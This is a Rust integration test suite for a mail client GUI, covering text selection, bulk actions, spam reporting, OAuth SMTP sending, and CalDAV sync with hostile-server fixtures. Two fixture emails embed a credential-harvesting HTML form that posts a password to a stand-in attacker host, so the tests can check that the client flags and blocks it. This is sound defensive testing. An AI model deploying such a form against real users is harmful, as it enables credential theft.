mod support;

#[cfg(target_os = "linux")]
#[path = "../../mail-backend/tests/support/dovecot.rs"]
mod dovecot;

use lizard::runtime::{RenderJob, SelectionFragment};
use lizard_mail_backend::{
    AccountKind, Backend, BackendConfig, CalDavEngineConfig, ContactAddress,
    CredentialStoragePolicy, ImapAccountEngineConfig, ImapCredential, ImapSecurity, ImapSettings,
    IngestMessage, MessageFilter, NewAccount, NewContact, NewSavedSearch, SearchRequest,
    SecretValue, SmtpAuthMethod, SmtpEngineConfig, SmtpSecurity, SmtpSettings, SubmissionStatus,
    UserClassification, WorkflowView,
};
use lizard_mail_gui::test_harness::{
    drag_select_rendered_text, GuiHarness, TestBulkAction, TestKey,
};
use std::io::{Read, Write};
use std::path::PathBuf;
use std::process::{Command, Stdio};
use std::sync::OnceLock;
use std::time::Duration;
use support::{caldav::CalDavServer, smtp::SmtpOAuthServer};
use tokio_util::sync::CancellationToken;

fn backend_config(path: &std::path::Path) -> BackendConfig {
    let mut config = BackendConfig::new(path);
    config.credential_storage = CredentialStoragePolicy::ProfileOnly;
    config
}

fn caldav_worker_path() -> Option<PathBuf> {
    let executable = std::env::current_exe().ok()?;
    executable
        .parent()
        .into_iter()
        .flat_map(std::path::Path::ancestors)
        .map(|directory| {
            directory.join(format!(
                "lizard-mail-caldav-worker{}",
                std::env::consts::EXE_SUFFIX
            ))
        })
        .find(|candidate| candidate.is_file())
}

fn caldav_worker_sandbox_available() -> bool {
    static AVAILABLE: OnceLock<bool> = OnceLock::new();
    *AVAILABLE.get_or_init(|| {
        if !cfg!(any(target_os = "linux", target_os = "macos", windows)) {
            eprintln!(
                "no CalDAV sandbox on this target; using the explicit integration-test adapter"
            );
            return false;
        }
        let Some(worker) = caldav_worker_path() else {
            eprintln!("CalDAV worker was not built; using the explicit integration-test adapter");
            return false;
        };
        let profile = tempfile::tempdir().expect("create CalDAV worker self-test profile");
        let output = std::process::Command::new(worker)
            .arg("--sandbox-self-test")
            .arg(profile.path())
            .output()
            .expect("run CalDAV worker sandbox self-test");
        if output.status.success() {
            return true;
        }
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(
            stderr.contains("Landlock sandbox was not fully enforced")
                && (stderr.contains("NotImplemented")
                    || stderr.contains("NotEnforced")
                    || stderr.contains("NotEnabled")
                    || stderr.contains("PartiallyEnforced")),
            "CalDAV worker failed for an unexpected reason: {stderr}"
        );
        eprintln!(
            "Landlock is unavailable; the worker failed closed and the GUI test is using the explicit in-process adapter"
        );
        false
    })
}

fn configure_caldav_test(gui: &mut GuiHarness, config: CalDavEngineConfig) {
    gui.set_caldav_config(config);
    if !caldav_worker_sandbox_available() {
        gui.use_in_process_caldav_for_test();
    }
}

fn dummy_account() -> NewAccount {
    NewAccount {
        name: "GUI fixture".into(),
        kind: AccountKind::Imap,
        credential_ref: None,
        imap: Some(ImapSettings {
            host: "127.0.0.1".into(),
            port: 9,
            username: "reader@example.test".into(),
            security: ImapSecurity::ImplicitTls,
        }),
    }
}

fn message(id: &str, subject: &str, body: &str, html: bool) -> Vec<u8> {
    format!(
        concat!(
            "From: Unfamiliar Sender <unknown-{id}@outside.example>\r\n",
            "To: Reader <reader@example.test>\r\n",
            "Date: Tue, 1 Dec 2026 12:00:00 +0000\r\n",
            "Message-ID: <{id}@outside.example>\r\n",
            "Subject: {subject}\r\n",
            "Content-Type: {content_type}; charset=utf-8\r\n",
            "\r\n",
            "{body}\r\n"
        ),
        id = id,
        subject = subject,
        content_type = if html { "text/html" } else { "text/plain" },
        body = body,
    )
    .into_bytes()
}

fn worker_selection_surface(
    html: &str,
    width: u32,
    height: u32,
) -> (String, Vec<SelectionFragment>) {
    let mut job = RenderJob::new(html, width, height);
    job.selection_geometry = true;
    let packet = serde_json::to_vec(&job).expect("encode renderer job");
    let mut child = Command::new(env!("CARGO_BIN_EXE_lizard-mail-gui"))
        .arg("worker-stdio")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("start disposable GUI renderer");
    let mut input = child.stdin.take().expect("renderer stdin");
    input
        .write_all(&(packet.len() as u64).to_le_bytes())
        .expect("renderer job length");
    input.write_all(&packet).expect("renderer job");
    drop(input);

    let mut output = child.stdout.take().expect("renderer stdout");
    let mut length = [0_u8; 8];
    output.read_exact(&mut length).expect("RGBA length");
    let rgba_length = u64::from_le_bytes(length) as usize;
    assert_eq!(rgba_length, width as usize * height as usize * 4);
    let mut rgba = vec![0_u8; rgba_length];
    output.read_exact(&mut rgba).expect("RGBA pixels");
    output.read_exact(&mut length).expect("metadata length");
    let metadata_length = usize::try_from(u64::from_le_bytes(length))
        .expect("renderer metadata length fits this platform");
    assert!(
        metadata_length <= 32 * 1024 * 1024,
        "renderer metadata exceeded the integration-test budget"
    );
    let mut metadata = vec![0_u8; metadata_length];
    output.read_exact(&mut metadata).expect("renderer metadata");
    let result = child.wait_with_output().expect("wait for renderer");
    assert!(
        result.status.success(),
        "renderer worker failed: {}",
        String::from_utf8_lossy(&result.stderr)
    );
    let metadata: serde_json::Value =
        serde_json::from_slice(&metadata).expect("decode renderer metadata");
    let selection_text = metadata["selection_text"]
        .as_str()
        .expect("decode logical selection text")
        .to_owned();
    let fragments = serde_json::from_value(metadata["selection_fragments"].clone())
        .expect("decode selection fragments");
    (selection_text, fragments)
}

fn phrase_fragment_range(
    selection_text: &str,
    fragments: &[SelectionFragment],
    phrase: &str,
) -> (usize, usize) {
    let phrase_start = selection_text
        .find(phrase)
        .expect("ordinary prose in logical selection text");
    let phrase_end = phrase_start + phrase.len();
    let start = fragments
        .iter()
        .position(|fragment| fragment.logical_end as usize > phrase_start)
        .expect("phrase start fragment");
    let end = fragments
        .iter()
        .position(|fragment| fragment.logical_end as usize >= phrase_end)
        .expect("phrase end fragment");
    (start, end)
}

#[test]
fn rendered_body_prose_is_drag_selectable_end_to_end() {
    const WIDTH: u32 = 480;
    const HEIGHT: u32 = 240;
    const PHRASE: &str = "Ordinary body prose survives a real drag.";
    let (selection_text, fragments) = worker_selection_surface(
        concat!(
            "<!doctype html><style>body{font:16px sans-serif}</style>",
            "<p>Ordinary body prose survives a real drag.</p>",
            "<p><a href=\"https://links.example.test\">https://links.example.test</a></p>"
        ),
        WIDTH,
        HEIGHT,
    );
    let (start_index, end_index) = phrase_fragment_range(&selection_text, &fragments, PHRASE);
    let point = |fragment: &SelectionFragment, fraction: f32| {
        (
            (fragment.x as f32 + fragment.width as f32 * fraction) / 60.0,
            (fragment.y as f32 + fragment.height as f32 * 0.5) / 60.0,
        )
    };
    let copied = drag_select_rendered_text(
        WIDTH,
        HEIGHT,
        selection_text,
        fragments.clone(),
        point(&fragments[start_index], 0.25),
        point(&fragments[end_index], 0.75),
    )
    .expect("ordinary rendered text is selected by the pointer drag");

    assert_eq!(copied.selected, PHRASE);
    assert_eq!(copied.primary_clipboard.as_deref(), Some(PHRASE));
    assert_eq!(copied.standard_clipboard.as_deref(), Some(PHRASE));
    assert!(!copied.selected.contains("links.example.test"));
}

#[test]
fn logical_selection_preserves_spaces_around_wrapped_links() {
    const URL: &str = "https://destination.example.test/a/long/path/that/wraps";
    let (selection_text, _) = worker_selection_surface(
        &format!(
            "<!doctype html><style>body{{font:16px sans-serif;overflow-wrap:break-word}}</style><p>Open <a href=\"{URL}\">{URL}</a> before continuing.</p>"
        ),
        340,
        240,
    );
    assert!(selection_text.contains(&format!("Open {URL} before continuing.")));
    assert!(!selection_text.contains("Openhttps://"));
    assert!(!selection_text.contains("wrapsbefore"));
}

#[test]
fn logical_selection_preserves_hard_line_breaks() {
    let (selection_text, _) = worker_selection_surface(
        "<!doctype html><style>body{font:16px sans-serif}</style><p>First line<br>Second line</p>",
        340,
        240,
    );
    assert!(selection_text.contains("First line\nSecond line"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn keyboard_interstitial_and_bulk_actions_use_the_real_gui_loop() {
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    backend
        .accounts()
        .add_with_credential(
            dummy_account(),
            ImapCredential::Password(SecretValue::new("unused")),
        )
        .await
        .unwrap();
    let dangerous = backend
        .messages()
        .ingest(IngestMessage::local(message(
            "security-interstitial",
            "Security interstitial fixture",
            "<p>Sign in to continue.</p><form action=\"https://evil.example/collect\"><input type=\"password\" name=\"password\"></form>",
            true,
        )))
        .await
        .unwrap();
    let ordinary = backend
        .messages()
        .ingest(IngestMessage::local(message(
            "ordinary",
            "Ordinary cold message",
            "Nothing needs doing.",
            false,
        )))
        .await
        .unwrap();
    backend
        .messages()
        .classify(dangerous, Some(UserClassification::NotSpam))
        .await
        .unwrap();
    backend
        .messages()
        .classify(ordinary, Some(UserClassification::NotSpam))
        .await
        .unwrap();
    assert!(backend
        .messages()
        .get(dangerous)
        .await
        .unwrap()
        .findings
        .iter()
        .any(|finding| finding.code == "interactive_credential_form"));
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    gui.press(TestKey::Character('3')).await.unwrap();
    let subjects = gui.snapshot().subjects;
    let position = subjects
        .iter()
        .position(|subject| subject == "Security interstitial fixture")
        .unwrap();
    for _ in 0..=position {
        gui.press(TestKey::ArrowDown).await.unwrap();
    }
    gui.press(TestKey::Enter).await.unwrap();
    let opened = gui.snapshot();
    assert_eq!(
        opened.active_subject.as_deref(),
        Some("Security interstitial fixture")
    );
    assert!(opened.active_message_blocked);
    assert!(opened.security_interstitial_visible);
    assert!(opened
        .active_finding_codes
        .iter()
        .any(|code| code == "interactive_credential_form"));
    assert!(!opened.restricted_override);

    gui.read_restricted().await.unwrap();
    let restricted = gui.snapshot();
    assert!(restricted.restricted_override);
    assert!(!restricted.security_interstitial_visible);
    gui.press(TestKey::Escape).await.unwrap();
    gui.select_all_visible().await.unwrap();
    assert_eq!(gui.snapshot().selected_count, 2);
    gui.apply_bulk(TestBulkAction::Done).await.unwrap();
    assert!(gui.snapshot().subjects.is_empty());

    let done = gui
        .backend()
        .unwrap()
        .messages()
        .list(MessageFilter {
            workflow: Some(WorkflowView::Done),
            ..MessageFilter::default()
        })
        .await
        .unwrap();
    assert_eq!(done.items.len(), 2);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn reporting_spam_updates_action_search_results() {
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    backend
        .contacts()
        .add(NewContact {
            display_name: "Known sender".into(),
            addresses: vec![ContactAddress {
                address: "known@example.test".into(),
                accepted_name: None,
            }],
        })
        .await
        .unwrap();
    for (offset, (id, subject)) in [
        ("keep", "Archive keep"),
        ("bulk", "Archive bulk"),
        ("reader", "Archive reader"),
    ]
    .into_iter()
    .enumerate()
    {
        backend.messages().ingest(IngestMessage {
            raw: format!("From: known@example.test\r\nSubject: {subject}\r\nMessage-ID: <{id}@example.test>\r\n\r\nHello.").into_bytes(),
            remote: None,
            received_at: Some(1_790_000_000 + offset as i64),
            user_classification: Some(UserClassification::NotSpam),
        }).await.unwrap();
    }
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.press(TestKey::Escape).await.unwrap();
    gui.press(TestKey::Character('1')).await.unwrap();
    assert_eq!(gui.snapshot().queue, "Action");
    gui.search("archive").await.unwrap();
    assert_eq!(
        gui.snapshot().subjects,
        ["Archive reader", "Archive bulk", "Archive keep"]
    );
    gui.press(TestKey::Enter).await.unwrap();
    assert_eq!(
        gui.snapshot().active_subject.as_deref(),
        Some("Archive reader")
    );
    gui.report_active_message_as_spam().await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Archive bulk", "Archive keep"]);
    gui.search("archive").await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Archive bulk", "Archive keep"]);

    let backend = gui.backend().unwrap();
    let first_page = backend
        .search()
        .search_inbox(SearchRequest {
            query: "subject:archive".into(),
            page_size: 1,
            cursor: None,
        })
        .await
        .unwrap();
    assert_eq!(first_page.items[0].subject.as_deref(), Some("Archive bulk"));
    let second_page = backend
        .search()
        .search_inbox(SearchRequest {
            query: "subject:archive".into(),
            page_size: 1,
            cursor: Some(first_page.next_cursor.unwrap()),
        })
        .await
        .unwrap();
    assert_eq!(
        second_page.items[0].subject.as_deref(),
        Some("Archive keep")
    );
    assert!(second_page.next_cursor.is_none());

    let saved = backend
        .saved_searches()
        .add(NewSavedSearch {
            name: "Bulk archive".into(),
            query: "subject:bulk".into(),
        })
        .await
        .unwrap();
    gui.run_saved_search(saved.id).await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Archive bulk"]);
    gui.select_all_visible().await.unwrap();
    gui.apply_bulk(TestBulkAction::ReportSpam).await.unwrap();
    assert!(gui.snapshot().subjects.is_empty());
    gui.run_saved_search(saved.id).await.unwrap();
    assert!(gui.snapshot().subjects.is_empty());
    gui.search("subject:archive").await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Archive keep"]);
    gui.search("subject:archive is:spam").await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Archive reader", "Archive bulk"]);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn done_shortcut_removes_the_conversation_and_opens_the_next_message() {
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    backend
        .contacts()
        .add(NewContact {
            display_name: "Known sender".into(),
            addresses: vec![ContactAddress {
                address: "known@example.test".into(),
                accepted_name: None,
            }],
        })
        .await
        .unwrap();
    for (subject, id, references, received_at) in [
        ("Keep this", "keep", "", 1_790_000_000),
        ("Finish this", "finish", "", 1_790_000_001),
        (
            "Re: Finish this",
            "reply",
            "In-Reply-To: <finish@example.test>\r\nReferences: <finish@example.test>\r\n",
            1_790_000_002,
        ),
    ] {
        backend
            .messages()
            .ingest(IngestMessage {
                raw: format!(
                    "From: known@example.test\r\nSubject: {subject}\r\nMessage-ID: <{id}@example.test>\r\n{references}\r\nHello."
                )
                .into_bytes(),
                remote: None,
                received_at: Some(received_at),
                user_classification: Some(UserClassification::NotSpam),
            })
            .await
            .unwrap();
    }
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.press(TestKey::Escape).await.unwrap();
    assert_eq!(
        gui.snapshot().subjects,
        ["Re: Finish this", "Finish this", "Keep this"]
    );
    gui.press(TestKey::Enter).await.unwrap();
    assert_eq!(
        gui.snapshot().active_subject.as_deref(),
        Some("Re: Finish this")
    );
    gui.press(TestKey::Character('d')).await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Keep this"]);
    assert_eq!(gui.snapshot().active_subject.as_deref(), Some("Keep this"));
    gui.press(TestKey::Character('1')).await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Keep this"]);

    let done = gui
        .backend()
        .unwrap()
        .messages()
        .list(MessageFilter {
            workflow: Some(WorkflowView::Done),
            ..MessageFilter::default()
        })
        .await
        .unwrap();
    assert_eq!(
        done.items
            .iter()
            .map(|message| message.subject.as_deref().unwrap())
            .collect::<Vec<_>>(),
        ["Re: Finish this", "Finish this"]
    );

    gui.press(TestKey::Character('d')).await.unwrap();
    assert!(gui.snapshot().subjects.is_empty());
    assert!(gui.snapshot().active_subject.is_none());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn repeated_done_keeps_advancing_past_the_first_page() {
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    backend
        .contacts()
        .add(NewContact {
            display_name: "Known sender".into(),
            addresses: vec![ContactAddress {
                address: "known@example.test".into(),
                accepted_name: None,
            }],
        })
        .await
        .unwrap();
    for index in 0..104 {
        backend
            .messages()
            .ingest(IngestMessage {
                raw: format!(
                    "From: known@example.test\r\nSubject: Conversation {index}\r\nMessage-ID: <done-{index}@example.test>\r\n\r\nHello."
                )
                .into_bytes(),
                remote: None,
                received_at: Some(1_790_000_000 + index),
                user_classification: Some(UserClassification::NotSpam),
            })
            .await
            .unwrap();
    }
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.press(TestKey::Escape).await.unwrap();
    assert_eq!(gui.snapshot().subjects.len(), 100);
    for _ in 0..100 {
        gui.press(TestKey::ArrowDown).await.unwrap();
    }
    gui.press(TestKey::Enter).await.unwrap();
    assert_eq!(
        gui.snapshot().active_subject.as_deref(),
        Some("Conversation 4")
    );

    for expected in [
        "Conversation 3",
        "Conversation 2",
        "Conversation 1",
        "Conversation 0",
    ] {
        gui.press(TestKey::Character('d')).await.unwrap();
        let snapshot = gui.snapshot();
        assert_eq!(snapshot.active_subject.as_deref(), Some(expected));
        assert!(snapshot.subjects.iter().any(|subject| subject == expected));
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn gui_composition_reaches_smtp_xoauth2_and_sent() {
    let server = SmtpOAuthServer::start().await;
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    let account = backend
        .accounts()
        .add_with_credential(
            dummy_account(),
            ImapCredential::OAuth2 {
                access_token: SecretValue::new("imap-unused-token"),
            },
        )
        .await
        .unwrap();
    backend
        .sending()
        .configure_smtp_with_credential(
            account.id,
            SmtpSettings {
                host: "localhost".into(),
                port: server.port,
                username: "sender@example.test".into(),
                security: SmtpSecurity::StartTls,
                auth: SmtpAuthMethod::XOAuth2,
            },
            ImapCredential::OAuth2 {
                access_token: SecretValue::new("smtp-oauth-token"),
            },
        )
        .await
        .unwrap();
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    let alias = gui
        .create_sending_alias(
            account.id,
            "alias@example.test",
            "My Alias",
            "reply-here@example.test",
        )
        .await
        .unwrap();
    gui.compose_and_enqueue_as(
        account.id,
        Some(alias),
        "recipient@example.test",
        "GUI OAuth delivery",
        "This body passed through draft review and the durable outbox.",
    )
    .await
    .unwrap();
    assert_eq!(gui.snapshot().outbox, 1);

    let backend = gui.backend().unwrap();
    let engine = backend
        .managed_smtp_engine(SmtpEngineConfig {
            connect_timeout: Duration::from_secs(3),
            command_timeout: Duration::from_secs(3),
            retry_initial: Duration::from_secs(1),
            retry_maximum: Duration::from_secs(2),
            use_webpki_roots: false,
            additional_root_certificates_der: vec![server.root_der.clone()],
            ..SmtpEngineConfig::default()
        })
        .await
        .unwrap();
    let completed = engine.send_due(&CancellationToken::new()).await.unwrap();
    assert_eq!(completed.len(), 1);
    assert_eq!(completed[0].status, SubmissionStatus::Sent);
    let transcript = server.finish().await;
    assert_eq!(transcript.oauth_user, "sender@example.test");
    assert_eq!(transcript.oauth_token, "smtp-oauth-token");
    assert_eq!(transcript.mail_from, "alias@example.test");
    assert_eq!(transcript.recipients, ["recipient@example.test"]);
    assert!(String::from_utf8_lossy(&transcript.raw).contains("Subject: GUI OAuth delivery"));
    assert!(String::from_utf8_lossy(&transcript.raw)
        .contains("From: \"My Alias\" <alias@example.test>"));
    assert!(String::from_utf8_lossy(&transcript.raw).contains("Reply-To: reply-here@example.test"));

    let folder = backend
        .folders()
        .add(lizard_mail_backend::NewFolder {
            account_id: Some(account.id),
            name: "Sent Items".into(),
            kind: lizard_mail_backend::FolderKind::Remote,
            remote_name: Some("Sent Items".into()),
        })
        .await
        .unwrap();
    backend.sync().ingest_imap_header_batch(account.id, folder.id, 7, vec![
        lizard_mail_backend::ImapFetchedHeaders {
            uid: 1,
            mod_sequence: None,
            flags: vec!["\\Seen".into()],
            internal_date: None,
            size_bytes: 256,
            has_attachment: false,
            headers: b"From: reader@example.test\r\nTo: recipient@example.test\r\nSubject: Sent from webmail\r\nMessage-ID: <webmail@example.test>\r\n\r\n".to_vec(),
        },
    ]).await.unwrap();

    gui.open_outgoing_sent().await.unwrap();
    let sent = gui.snapshot();
    assert_eq!(sent.screen, "sent");
    assert_eq!(sent.sent_submissions, 1);
    assert!(sent
        .subjects
        .iter()
        .any(|subject| subject == "GUI OAuth delivery"));
    assert!(sent
        .subjects
        .iter()
        .any(|subject| subject == "Sent from webmail"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn carddav_account_form_requires_credentials_and_returns_to_contacts() {
    let profile = tempfile::tempdir().unwrap();
    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    gui.open_address_books().await.unwrap();
    assert_eq!(gui.snapshot().screen, "carddav");
    gui.start_carddav_account().await.unwrap();
    assert_eq!(gui.snapshot().status, "Enter a password or OAuth token");
    gui.press(TestKey::Escape).await.unwrap();
    assert_eq!(gui.snapshot().screen, "carddav");
    gui.press(TestKey::Escape).await.unwrap();
    assert_eq!(gui.snapshot().screen, "contacts");
    let backend = gui.backend().unwrap();
    assert!(backend
        .carddav()
        .directory()
        .await
        .unwrap()
        .accounts
        .is_empty());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn gui_discovers_and_syncs_caldav_with_oauth_and_private_tls() {
    let server = CalDavServer::start().await;
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    let account = backend
        .calendar_accounts()
        .add_with_credential(
            "Calendar fixture",
            &server.base_url,
            "reader@example.test",
            ImapCredential::OAuth2 {
                access_token: SecretValue::new("calendar-oauth-token"),
            },
        )
        .await
        .unwrap();
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    configure_caldav_test(
        &mut gui,
        CalDavEngineConfig {
            request_timeout_seconds: 3,
            use_webpki_roots: false,
            additional_root_certificates_der: vec![server.root_der.clone()],
            ..CalDavEngineConfig::default()
        },
    );
    gui.open_calendars().await.unwrap();
    assert_eq!(gui.snapshot().calendar_accounts, 1);
    gui.discover_calendar_account(account.id).await.unwrap();
    let snapshot = gui.snapshot();
    assert_eq!(snapshot.calendars, 1, "{}", snapshot.status);
    let calendar = gui
        .backend()
        .unwrap()
        .calendars()
        .list(None)
        .await
        .unwrap()
        .remove(0);
    gui.open_calendar(calendar.id).await.unwrap();
    gui.sync_calendar(calendar.id).await.unwrap();
    let snapshot = gui.snapshot();
    assert_eq!(snapshot.screen, "calendar_events");
    assert_eq!(snapshot.calendar_events, 1);
    assert_eq!(snapshot.status, "1 calendar events");
    let requests = server.requests();
    assert!(requests.len() >= 6);
    assert!(requests
        .iter()
        .all(|request| request.authorization.as_deref() == Some("Bearer calendar-oauth-token")));
    assert!(requests
        .iter()
        .any(|request| request.method == "REPORT" && request.path.ends_with("/primary/")));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hostile_caldav_response_is_bounded_before_it_reaches_gui_state() {
    let server = CalDavServer::start_oversized().await;
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    let account = backend
        .calendar_accounts()
        .add_with_credential(
            "Hostile calendar fixture",
            &server.base_url,
            "reader@example.test",
            ImapCredential::OAuth2 {
                access_token: SecretValue::new("calendar-oauth-token"),
            },
        )
        .await
        .unwrap();
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    configure_caldav_test(
        &mut gui,
        CalDavEngineConfig {
            request_timeout_seconds: 3,
            max_xml_response_bytes: 512,
            use_webpki_roots: false,
            additional_root_certificates_der: vec![server.root_der.clone()],
            ..CalDavEngineConfig::default()
        },
    );
    gui.open_calendars().await.unwrap();
    gui.discover_calendar_account(account.id).await.unwrap();
    let snapshot = gui.snapshot();
    assert_eq!(snapshot.calendars, 0);
    assert!(
        snapshot.status.contains("response exceeds the 512-byte limit"),
        "{}",
        snapshot.status
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn caldav_oauth_credential_never_follows_a_cross_origin_redirect() {
    let server = CalDavServer::start_cross_origin_redirect().await;
    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    let account = backend
        .calendar_accounts()
        .add_with_credential(
            "Redirecting calendar fixture",
            &server.base_url,
            "reader@example.test",
            ImapCredential::OAuth2 {
                access_token: SecretValue::new("calendar-oauth-token"),
            },
        )
        .await
        .unwrap();
    drop(backend);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    configure_caldav_test(
        &mut gui,
        CalDavEngineConfig {
            request_timeout_seconds: 3,
            use_webpki_roots: false,
            additional_root_certificates_der: vec![server.root_der.clone()],
            ..CalDavEngineConfig::default()
        },
    );
    gui.open_calendars().await.unwrap();
    gui.discover_calendar_account(account.id).await.unwrap();
    let snapshot = gui.snapshot();
    assert_eq!(snapshot.calendars, 0);
    assert!(snapshot.status.contains("CalDAV discovery failed"));
    let requests = server.requests();
    assert_eq!(requests.len(), 2, "{}", snapshot.status);
    assert!(requests.iter().any(|request| request.path == "/dav/"));
    assert!(requests
        .iter()
        .any(|request| request.path == "/.well-known/caldav"));
}

#[cfg(target_os = "linux")]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
#[ignore = "requires Docker and the digest-pinned Dovecot image"]
async fn cached_dovecot_message_remains_readable_after_the_server_disappears() {
    use dovecot::DovecotContainer;
    use iced::futures::future::BoxFuture;
    use lizard_mail_backend::{CredentialProvider, ImapSyncIsolationConfig};
    use std::path::PathBuf;
    use std::sync::Arc;

    struct DovecotCredentials;

    impl CredentialProvider for DovecotCredentials {
        fn resolve<'a>(
            &'a self,
            _reference: &'a str,
        ) -> BoxFuture<'a, lizard_mail_backend::Result<ImapCredential>> {
            Box::pin(async { Ok(ImapCredential::Password(SecretValue::new("password"))) })
        }
    }

    fn sync_worker_path() -> PathBuf {
        let executable = std::env::current_exe().expect("locate GUI integration test");
        executable
            .parent()
            .into_iter()
            .flat_map(std::path::Path::ancestors)
            .map(|directory| directory.join("lizard-mail-sync-worker"))
            .find(|candidate| candidate.is_file())
            .unwrap_or_else(|| {
                panic!(
                    "lizard-mail-sync-worker was not built beside an ancestor of {}",
                    executable.display()
                )
            })
    }

    fn sync_worker_sandbox_available(worker: &std::path::Path) -> bool {
        // The self-test deliberately creates a synthetic database and
        // credential tree, so it must never run against the real fixture
        // profile.
        let sandbox_profile = tempfile::tempdir().expect("create worker self-test profile");
        let output = std::process::Command::new(worker)
            .arg("--sandbox-self-test")
            .arg(sandbox_profile.path())
            .output()
            .expect("run IMAP worker sandbox self-test");
        if output.status.success() {
            return true;
        }
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(
            stderr.contains("Landlock sandbox was not fully enforced")
                && (stderr.contains("NotImplemented") || stderr.contains("NotEnabled")),
            "IMAP worker failed for an unexpected reason: {stderr}"
        );
        false
    }

    let dovecot = DovecotContainer::start().await;
    let raw = message(
        "dovecot-offline",
        "Dovecot offline cache",
        "<p>Cached before disconnect.</p><form action=\"https://evil.example/collect\"><input type=\"password\"></form>",
        true,
    );
    let mut session = dovecot.login().await;
    session
        .append("INBOX", None, None, raw.clone())
        .await
        .unwrap();

    let profile = tempfile::tempdir().unwrap();
    let backend = Backend::open(backend_config(profile.path())).await.unwrap();
    let account = backend
        .accounts()
        .add_with_credential(
            NewAccount {
                name: "Dovecot GUI fixture".into(),
                kind: AccountKind::Imap,
                credential_ref: None,
                imap: Some(ImapSettings {
                    host: "localhost".into(),
                    port: dovecot.port,
                    username: "reader@example.test".into(),
                    security: ImapSecurity::StartTls,
                }),
            },
            ImapCredential::Password(SecretValue::new("password")),
        )
        .await
        .unwrap();
    let worker = sync_worker_path();
    let engine_config = ImapAccountEngineConfig {
        use_webpki_roots: false,
        additional_root_certificates_der: vec![dovecot.certificate_der.clone()],
        ..ImapAccountEngineConfig::default()
    };
    if sync_worker_sandbox_available(&worker) {
        backend
            .isolated_imap_account_engine(
                Arc::new(DovecotCredentials),
                engine_config,
                ImapSyncIsolationConfig {
                    worker_path: worker,
                    ..ImapSyncIsolationConfig::default()
                },
            )
            .unwrap()
            .sync_once(account.id)
            .await
            .unwrap();
    } else {
        eprintln!(
            "Landlock is unavailable; the worker failed closed and this test is using the explicit in-process test adapter"
        );
        backend
            .managed_imap_account_engine_in_process(engine_config)
            .unwrap()
            .sync_once(account.id)
            .await
            .unwrap();
    }
    let stored = backend
        .messages()
        .list(MessageFilter::default())
        .await
        .unwrap();
    assert_eq!(stored.items.len(), 1);
    assert_eq!(
        backend.messages().raw(stored.items[0].id).await.unwrap(),
        raw
    );
    backend
        .messages()
        .classify(stored.items[0].id, Some(UserClassification::NotSpam))
        .await
        .unwrap();
    session.logout().await.unwrap();
    drop(backend);
    drop(dovecot);

    let mut gui = GuiHarness::open(profile.path()).await.unwrap();
    gui.stop_smtp_worker();
    gui.press(TestKey::Character('3')).await.unwrap();
    assert_eq!(gui.snapshot().subjects, ["Dovecot offline cache"]);
    gui.press(TestKey::Enter).await.unwrap();
    let opened = gui.snapshot();
    assert_eq!(
        opened.active_subject.as_deref(),
        Some("Dovecot offline cache")
    );
    assert!(opened.active_message_blocked);
    assert!(opened.security_interstitial_visible);
    assert!(opened
        .active_finding_codes
        .iter()
        .any(|code| code == "interactive_credential_form"));
}
